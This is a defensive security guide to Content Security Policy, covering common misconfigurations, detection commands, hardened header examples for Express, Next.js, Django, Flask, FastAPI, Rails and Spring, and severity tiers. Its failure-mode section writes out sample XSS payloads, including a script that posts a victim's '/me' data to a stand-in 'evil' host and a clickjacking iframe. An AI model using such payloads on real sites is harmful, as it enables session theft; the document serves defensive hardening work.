# Content Security Policy (CSP)

## What it is

`Content-Security-Policy` is the browser's allow-list for which origins, scripts, styles, and connections a page is permitted to load. A correctly configured CSP turns an XSS vulnerability — a critical exploit — into a click-through console error, because the injected `<script>` simply refuses to run. The two correct modern shapes are **nonce-based** (`script-src 'self' 'nonce-{random}' 'strict-dynamic'`) for server-rendered apps and **hash-based** (`script-src 'sha256-...'`) for static sites with a fixed set of inline scripts. Anything with `'unsafe-inline'` or `'unsafe-eval'` is not a working CSP — it's a CSP-shaped header.

## How it fails

- **`unsafe-inline` everywhere** — `script-src 'self' 'unsafe-inline'`. Input: an attacker injects `<script>fetch('/me').then(r=>fetch('//evil',{method:'POST',body:r}))</script>` via any XSS sink → outcome: it runs in your origin and steals the session. The CSP did nothing.
- **`unsafe-eval` re-permits the dangerous APIs** — your build tool needs it for `eval`-based templates, so you add it to CSP. Input: an attacker injects `<img src=x onerror="eval(atob('...'))">` → outcome: same outcome as no CSP at all.
- **Wildcard host whitelists** — `script-src 'self' https://*.s3.amazonaws.com`. Input: an attacker uploads a JS payload to any S3 bucket → outcome: they can pivot any XSS sink into a script include the CSP happily allows.
- **`data:` allowed in `script-src` or `default-src`** — Input: `<script src="data:text/javascript,evil()"></script>` → outcome: browser executes the inline payload as if it were a real URL include.
- **CSP only sent on the HTML, not on JSON / error pages** — Input: an attacker discovers a JSON endpoint that reflects a `callback=` parameter and triggers a content-sniff on legacy browsers → outcome: HTML parsing fires without any CSP at all.
- **Report-Only forever** — `Content-Security-Policy-Report-Only` was supposed to be a staging step before flipping to `Content-Security-Policy`. Two years later it still hasn't been flipped. Input: any XSS → outcome: the browser logs a CSP violation report and runs the script anyway.
- **`frame-ancestors` missing** — even with a great `script-src`, the page can be iframed for clickjacking. Input: `<iframe src=yoursite>` on `evil.com` → outcome: the user clicks a transparent overlay that targets your "Confirm transfer" button.

## How to detect

**Static (source review):**

```sh
rg -n "Content-Security-Policy" --type-add 'web:*.{js,ts,py,rb,java,kt,go,toml,yml,yaml,conf,json,html}' --type web
```

Things to flag immediately (and matched by the ban list — see `no-csp-unsafe-inline` and `no-csp-unsafe-eval` in `SECURITY.md`):

- `'unsafe-inline'` in `script-src` or `default-src`
- `'unsafe-eval'` in `script-src` or `default-src`
- `*` as the entire value of any directive
- Hostnames with leading wildcards in `script-src` (`https://*` or `https://*.user-content.example`)
- Missing `default-src` (then `script-src`, `style-src`, etc. inherit `*` per CSP semantics)
- `Content-Security-Policy-Report-Only` shipped in production without an active enforcing policy

**Live (probe — requires probe-auth):**

```sh
node skill/scripts/csp-eval.mjs https://your-origin.example.com
node skill/scripts/csp-eval.mjs "default-src 'self'; script-src 'self' 'unsafe-inline' https://*"
```

The first form fetches the URL and parses the live header; the second analyses a literal policy string. Output flags each directive with `unsafe-inline`, `unsafe-eval`, `data:`, `*`, or `https://*.` patterns, plus missing `default-src` / `script-src` / `frame-ancestors` / `object-src 'none'`.

Quick manual cross-check using Google's evaluator: paste the header into [csp-evaluator.withgoogle.com](https://csp-evaluator.withgoogle.com/).

## How to fix

The two canonical modern shapes:

**Nonce + `strict-dynamic` (server-rendered, recommended for most apps):**

```
Content-Security-Policy:
  default-src 'self';
  script-src 'nonce-{random}' 'strict-dynamic' https: 'unsafe-inline';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  require-trusted-types-for 'script';
  report-uri /csp-report;
```

The trailing `'unsafe-inline'` is a *fallback* for ancient browsers that don't understand nonces; modern browsers ignore it when a nonce is present. `https:` is similarly the fallback for browsers without `'strict-dynamic'`. `'strict-dynamic'` lets a nonce'd script load further scripts dynamically, which is what every modern bundler does.

**Hash-based (static sites, fully known inline scripts):**

```
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'sha256-AbCdEf12...' 'sha256-XyZ34...';
  style-src 'self' 'sha256-...';
  object-src 'none'; base-uri 'none'; frame-ancestors 'none';
```

Generate hashes:

```sh
echo -n "console.log('hello')" | openssl dgst -sha256 -binary | openssl base64 -A
```

**Universal hardening rules:**

- `object-src 'none'` (Flash/legacy plugin XSS class).
- `base-uri 'none'` (prevents `<base>` rewrites for relative-URL hijacking).
- `frame-ancestors 'none'` or specific allow-list (replaces `X-Frame-Options`).
- `form-action 'self'` (stops form hijacking to attacker domains).
- `upgrade-insecure-requests` if you have any legacy `http://` references.
- Ship `report-uri` or `report-to` and read the reports — CSP without telemetry is half-deployed.

### Express

```js
import crypto from 'node:crypto'
import helmet from 'helmet'

app.use((req, res, next) => {
  res.locals.nonce = crypto.randomBytes(16).toString('base64')
  next()
})

app.use(helmet.contentSecurityPolicy({
  useDefaults: false,
  directives: {
    defaultSrc: ["'self'"],
    scriptSrc: [(_, res) => `'nonce-${res.locals.nonce}'`, "'strict-dynamic'", 'https:', "'unsafe-inline'"],
    styleSrc: ["'self'", "'unsafe-inline'"],
    imgSrc: ["'self'", 'data:'],
    objectSrc: ["'none'"],
    baseUri: ["'none'"],
    frameAncestors: ["'none'"],
    formAction: ["'self'"],
    upgradeInsecureRequests: [],
    reportUri: ['/csp-report'],
  },
}))

// Template usage: <script nonce="<%= nonce %>">...</script>
```

### Next.js

App Router middleware that injects a per-request nonce and the header in one place:

```js
// middleware.ts
import { NextResponse } from 'next/server'

export function middleware(request) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64')
  const csp = [
    "default-src 'self'",
    `script-src 'nonce-${nonce}' 'strict-dynamic' https: 'unsafe-inline'`,
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: blob:",
    "connect-src 'self' https://api.example.com",
    "object-src 'none'",
    "base-uri 'none'",
    "frame-ancestors 'none'",
    "form-action 'self'",
    "upgrade-insecure-requests",
  ].join('; ')

  const headers = new Headers(request.headers)
  headers.set('x-nonce', nonce)
  const res = NextResponse.next({ request: { headers } })
  res.headers.set('Content-Security-Policy', csp)
  return res
}

export const config = { matcher: '/((?!_next/static|favicon.ico).*)' }
```

Read the nonce in a server component via `headers().get('x-nonce')` and pass it to `<Script nonce={...}>`.

### Django

`django-csp` is the standard middleware:

```py
# settings.py
INSTALLED_APPS += ['csp']
MIDDLEWARE += ['csp.middleware.CSPMiddleware']

CSP_DEFAULT_SRC = ("'self'",)
CSP_SCRIPT_SRC = ("'self'", "'strict-dynamic'")
CSP_INCLUDE_NONCE_IN = ('script-src',)  # adds 'nonce-{random}' per request
CSP_STYLE_SRC = ("'self'",)
CSP_IMG_SRC  = ("'self'", 'data:')
CSP_OBJECT_SRC = ("'none'",)
CSP_BASE_URI = ("'none'",)
CSP_FRAME_ANCESTORS = ("'none'",)
CSP_FORM_ACTION = ("'self'",)
CSP_UPGRADE_INSECURE_REQUESTS = True
CSP_REPORT_URI = '/csp-report'
```

Template: `<script nonce="{{ request.csp_nonce }}">…</script>`.

### Flask

```py
from flask import Flask, g, render_template_string
import secrets

app = Flask(__name__)

@app.before_request
def gen_nonce(): g.nonce = secrets.token_urlsafe(16)

@app.after_request
def set_csp(resp):
    resp.headers['Content-Security-Policy'] = (
        f"default-src 'self'; "
        f"script-src 'nonce-{g.nonce}' 'strict-dynamic' https: 'unsafe-inline'; "
        f"style-src 'self' 'unsafe-inline'; img-src 'self' data:; "
        f"object-src 'none'; base-uri 'none'; frame-ancestors 'none'; "
        f"form-action 'self'; upgrade-insecure-requests; report-uri /csp-report"
    )
    return resp
```

### FastAPI

```py
from fastapi import FastAPI, Request
from starlette.middleware.base import BaseHTTPMiddleware
import secrets

class CSP(BaseHTTPMiddleware):
    async def dispatch(self, request: Request, call_next):
        nonce = secrets.token_urlsafe(16)
        request.state.csp_nonce = nonce
        resp = await call_next(request)
        resp.headers['Content-Security-Policy'] = (
            f"default-src 'self'; "
            f"script-src 'nonce-{nonce}' 'strict-dynamic' https: 'unsafe-inline'; "
            "style-src 'self' 'unsafe-inline'; img-src 'self' data:; "
            "object-src 'none'; base-uri 'none'; frame-ancestors 'none'; "
            "form-action 'self'; upgrade-insecure-requests; report-uri /csp-report"
        )
        return resp

app = FastAPI()
app.add_middleware(CSP)
```

### Rails

```ruby
# config/initializers/content_security_policy.rb
Rails.application.config.content_security_policy do |policy|
  policy.default_src :self
  policy.script_src  :self, :strict_dynamic, :https
  policy.style_src   :self, :unsafe_inline
  policy.img_src     :self, :data
  policy.object_src  :none
  policy.base_uri    :none
  policy.frame_ancestors :none
  policy.form_action :self
  policy.report_uri  '/csp-report'
end

Rails.application.config.content_security_policy_nonce_generator = ->(req) { SecureRandom.base64(16) }
Rails.application.config.content_security_policy_nonce_directives = %w(script-src)

# View: <%= javascript_tag nonce: true do %>
```

### Spring

```java
@Bean
SecurityFilterChain csp(HttpSecurity http) throws Exception {
  http.headers(headers -> headers
    .contentSecurityPolicy(csp -> csp.policyDirectives(
      "default-src 'self'; " +
      "script-src 'self' 'strict-dynamic' https:; " +
      "object-src 'none'; base-uri 'none'; frame-ancestors 'none'; " +
      "form-action 'self'; upgrade-insecure-requests; " +
      "report-uri /csp-report"
    ))
  );
  return http.build();
}
```

Per-request nonce injection requires a small filter that places the nonce on a request attribute and rewrites the directive — Spring doesn't bake this in.

### Static sites

Set the header at the edge (`_headers`, `vercel.json`, or `netlify.toml` — see `headers.md`). For a static site you typically don't need nonces; hash all inline `<script>` blocks instead and ship one fixed policy. The `csp-eval.mjs` script accepts the literal header so you can lint the file before deploying.

### Bonus: `Trusted Types`

If your codebase is JS-heavy, enable `require-trusted-types-for 'script'` and migrate sinks (`innerHTML`, `document.write`) to a Trusted Types policy. This shuts down DOM XSS at the sink level even when an injection slips past CSP. See `xss.md` for the migration approach.

## Severity criteria

Cite the [severity ladder](../../SECURITY.md#severity-ladder) by tier name.

- **No CSP at all on an app with any user-supplied HTML, rich text, or third-party scripts** → **P1** (an XSS landing here is unmitigated).
- **CSP present but with `'unsafe-inline'` or `'unsafe-eval'` on `script-src`** → **P1** (matches ban-list entries `no-csp-unsafe-inline`, `no-csp-unsafe-eval`). The header is a fig leaf, not a control.
- **CSP missing `frame-ancestors`** on auth/billing/admin → **P1** (clickjacking). On a marketing page → **P3**.
- **CSP missing `object-src 'none'` / `base-uri 'none'`** → **P2** (defense-in-depth gaps that turn small bugs into XSS).
- **Wildcard host (`https://*` or `*` directive)** → **P2** (CDN takeover or open-redirect chain lands in your origin).
- **`Content-Security-Policy-Report-Only` shipped in production with no enforcing CSP** → **P2** (the policy is staged, not enforced — easy mistake, attacker is gleeful).
- **CSP shipped but on a static-only page with no inputs and no third-party JS** → **P3** (hardening gap; promote if the page touches auth or PII).

## References

- OWASP: [Content Security Policy Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html)
- W3C: [CSP Level 3 spec](https://www.w3.org/TR/CSP3/)
- CWE: [CWE-1021 Improper Restriction of Rendered UI Layers](https://cwe.mitre.org/data/definitions/1021.html), [CWE-79 XSS](https://cwe.mitre.org/data/definitions/79.html)
- MDN: [Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy), [`strict-dynamic`](https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Security-Policy/Sources#strict-dynamic), [Trusted Types](https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API)
- Tools: [Google CSP Evaluator](https://csp-evaluator.withgoogle.com/), [Report-URI](https://report-uri.com/) for hosted CSP reporting
